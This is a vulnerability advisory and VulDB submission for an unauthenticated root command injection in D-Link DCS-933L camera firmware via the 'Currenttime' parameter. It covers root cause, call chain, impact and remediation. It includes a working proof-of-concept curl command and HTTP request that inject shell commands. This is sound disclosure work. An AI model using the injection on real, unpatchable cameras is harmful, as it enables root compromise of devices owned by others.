# [CVE-TBD] D-Link DCS-933L v1.14.11 Unauthenticated OS Command Injection via `Currenttime`

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-933L
- Version or Commit: v1.14.11
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A command injection vulnerability was discovered in D-Link DCS-933L firmware v1.14.11. The alphapd web server evaluates the HTTP request parameter "Currenttime" in websKernalParameter() (0x00410eb8) on every request that passes URL authorisation, before the per-URL handler runs. When the date stored in the RTC is later than the system clock - the normal condition after boot, before the clock has been synchronised - the parameter value is formatted with sprintf() into a 64-byte stack buffer using the format string "date -s %s &" and the result is passed to doSystem(), which executes it via system(). Shell metacharacters in the parameter are not escaped, so an unauthenticated attacker can append arbitrary operating-system commands. The endpoint /cgi/common.cgi requires no credentials and reaches this code path; only a syntactically valid Referer header matching the camera host is needed. Reproduction: curl -H "Referer: http://<host>/wizard.htm" "http://<host>/cgi/common.cgi?Currenttime=2099-01-01%3Bcat%3C/etc_ro/build%3E/tmp/pwned%3B%23" executes /bin/sh -c 'date -s 2099-01-01;cat</etc_ro/build>/tmp/pwned;# &' and creates /tmp/pwned containing the firmware build identifier on the device (verified on re-hosted v1.14.11: /tmp/pwned contains the /etc_ro/build content and the daemon log records "date: invalid date '2099-01-01'" from the injected shell). alphapd runs as root, so the injected command executes with administrative privileges. The same sprintf() writes into a 64-byte stack buffer without a bound and additionally corrupts the stack for long values. v1.14.11 is the last published DCS-933L firmware (EOL, no fix available). Proposed CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H (8.1).
```

---

## Technical Disclosure

### Summary

D-Link DCS-933L firmware v1.14.11 ships `alphapd`, a GoAhead-derived web server that also
implements the device's whole management plane. `alphapd` reads an HTTP request parameter
named `Currenttime`, interpolates it into a shell command with `sprintf()`, and executes the
result with `system()` via `doSystem()`. The parameter is attacker-controlled and is not
sanitised, which yields unauthenticated operating-system command injection whenever the
device clock is behind the battery-backed RTC. The identical defect was documented for the
sibling models DCS-932L (v1.14.04) and DCS-930L (v1.16.04); this entry records it for the
DCS-933L, whose final firmware v1.14.11 still contains the vulnerable code and for which
no CVE record exists.

### Affected Product and Firmware

| Field | Value |
| --- | --- |
| Vendor | D-Link |
| Product | DCS-933L (Day/Night Cloud Camera 1150, hardware revision A1) |
| Tested firmware | v1.14.11 (build date 2016-12-14, released Feb 2017; final EOL firmware) |
| Image file | `dcs933l_v1.14.11.bin`, 8,388,608 bytes |
| SHA-256 | `fd70e272003f099ee62f8053e88487f7cf29fa86cc5ea1ba2271561d07a891f3` |
| CPU / ABI | Ralink RT3352, MIPS32 little-endian, MIPS-II, uClibc 0.9.28 |
| Vulnerable binary | `/bin/alphapd`, 372,336 bytes, MD5 `bda010afc789ba48fe9d7c1bc27a734e` |

The image contains a U-Boot bootloader, an LZMA uImage kernel (Linux 2.6.21) and an
LZMA-compressed cpio root filesystem containing `/bin/alphapd`, started by
`/sbin/web.sh`. The binary exports 582 dynamic symbols, which makes function-level
identification exact.

### Vulnerability Details and Root Cause

`websKernalParameter()` (`0x00410eb8`) runs for every request from
`websUrlProcessRequest()` after query/POST variables have been stored:

```c
if (websTestVar(wp, "Currenttime") != 0) {
    time_t now; time(&now);
    struct tm *tm = localtime(&now);          /* kernel clock  */
    char rtc[0x20];
    getSysInfoBuffer(4, rtc, 0x20);           /* RTC via /dev/gpio ioctl */
    rtc[4] = 0; rtc[7] = 0; rtc[10] = 0;
    if (atoi(rtc) > tm->tm_year+1900 || /* ... month/day comparison, RTC ahead */) {
        char cmd[64];                         /* 64-byte stack buffer */
        char *v = websGetVar(wp, "Currenttime", "");
        char *sp = strchr(v, ' ');
        if (sp) { *sp = 0; sprintf(cmd, "date -s %s &", v); doSystem(cmd); v = sp + 1; }
        sprintf(cmd, "date -s %s &", v);      /* unbounded write   */
        doSystem(cmd);                        /* system() as root  */
    }
    ... /* TimeZone handling follows */
}
```

Call sequence confirmed at `0x00410ef8` (`websTestVar "Currenttime"`), `0x00410fc8`
(`time`), `0x00410fe0` (`localtime`), `0x0041100c` (`getSysInfoBuffer` id 4),
`0x00411094` (`websGetVar "Currenttime"`), `0x004110cc` (`strchr` ' '), `0x004110fc` and
`0x00411130` (`sprintf "date -s %s &"`), `0x00411114` and `0x00411148` (`doSystem`).

### Vulnerable Component / Function / Call Chain

```
alphapd (HTTP, port 80/second port)
 └─ websUrlProcessRequest        0x00417700
     └─ websKernalParameter      0x00410eb8     <-- vulnerable function
         ├─ websTestVar          0x0040f82c   ("Currenttime")
         ├─ getSysInfoBuffer     0x0040ec10   (open /dev/gpio + ioctl, id 4 = RTC)
         ├─ websGetVar           0x0040f86c
         ├─ strchr               PLT (' ')
         ├─ sprintf              PLT ("date -s %s &", value)   <-- CWE-78 + CWE-121
         └─ doSystem             0x00416d7c
             └─ system           PLT  -> /bin/sh -c
```

### Authentication Requirements and Attack Conditions

- **Credentials: none.** `/cgi/common.cgi` is served without authentication (level 0); the
  request only needs a `Referer` header whose host equals the `Host` header.
- **Device state:** the RTC must hold a later date than the kernel clock. This holds after
  every power cycle until NTP synchronises (the kernel clock starts at the build epoch), so
  the condition is the device's normal post-boot state and re-appears on every restart or
  network change.
- **Network position:** the camera web interface (LAN, or internet when port-forwarded).

### Proof of Concept and Reproduction

Baseline:

```
GET /cgi/common.cgi HTTP/1.1
Host: <host>
Referer: http://<host>/wizard.htm
```

Response: `200` with the model/version/network block, no side effects.

Injection (full request in `poc-request.txt`):

```
GET /cgi/common.cgi?Currenttime=2099-01-01%3Bcat%3C/etc_ro/build%3E/tmp/pwned%3B%23 HTTP/1.1
Host: <host>
Referer: http://<host>/wizard.htm
```

The daemon executes `/bin/sh -c 'date -s 2099-01-01;cat</etc_ro/build>/tmp/pwned;# &'`;
`date` sets or rejects the clock, `cat</etc_ro/build>/tmp/pwned` copies the firmware build
identifier, and `#` masks the trailing `&`. No spaces are required (the parser splits the
value at the first space, and shell input redirection avoids them).

### Observed Results and Evidence

The firmware was re-hosted with `qemu-mipsel-static` (user mode) over the extracted cpio
root filesystem with a file-backed `libnvram` replacement and an `LD_PRELOAD` shim that
answers the `/dev/gpio` sysinfo-RTC ioctl with a future date; **no `alphapd` code was
modified**.

1. Baseline request returns `200`, no file operations.
2. The malicious request returns `200`; `/tmp/pwned` is created containing the contents of
   `/etc_ro/build`, and the daemon log records `date: invalid date '2099-01-01'` emitted by
   the injected `/bin/sh` command line - direct evidence of command execution.
3. Requests without a `Currenttime` parameter never reach the `sprintf`/`doSystem` pair.

### Security Impact

`alphapd` runs as root. An unauthenticated LAN attacker (or any internet attacker where the
camera is port-forwarded, during the post-boot window) executes arbitrary operating-system
commands with administrative privileges: disclosure of the stored administrator credentials,
reconfiguration, persistent access, and use of the camera as a network pivot. The unbounded
`sprintf` into the 64-byte stack buffer additionally yields stack corruption for long
values (same statement, CWE-121), although the injection path alone is sufficient for full
compromise.

### CWE and CVSS

- Primary weakness: `CWE-78` - Improper Neutralization of Special Elements used in an OS
  Command ('OS Command Injection')
- Secondary weakness: `CWE-121` - Stack-based Buffer Overflow (same statement)
- Proposed CVSS v3.1: `AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` (8.1)
- With the camera exposed to the internet: `AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` (8.6)

`AC:H` reflects the RTC-ahead-of-clock precondition, which is the normal post-boot state
but is not attacker-controlled directly.

### Related CVEs / Novelty Analysis

- The same code defect in the DCS-932L v1.14.04 and DCS-930L v1.16.04 builds of `alphapd`
  is documented by this team (DCS932L-F1, DCS930L-F1); the DCS-933L shares the code base
  and the vulnerability is confirmed present and exploitable in its final firmware
  v1.14.11. Per CNA rules each product model requires its own record; no CVE or advisory
  names the DCS-933L for this defect.
- `CVE-2016-11021` (setSystemCommand) and `CVE-2019-10999` (WEPEncryption) are different
  parameters, handlers and sinks in the same binary.
- The 2024-2026 DCS-932L 2.18.x CVE series concerns different binaries/functions on a
  different firmware branch.

### Suggested Remediation

- Set the clock with `settimeofday()`/`clock_settime()` instead of a shell command, or
  validate `Currenttime` against a strict date pattern (`[0-9: -]`) before use.
- Replace the unbounded `sprintf` with a length-checked formatting call and bound the
  accepted parameter length.
- Move time handling out of the generic per-request path into the authenticated
  time-configuration endpoint.

### Disclosure Status

- Verified on re-hosted v1.14.11 firmware: 2026-11.
- Not yet reported to D-Link; product is EOL (no vendor patch expected).
- CVE identifier to be requested via VulDB submission.
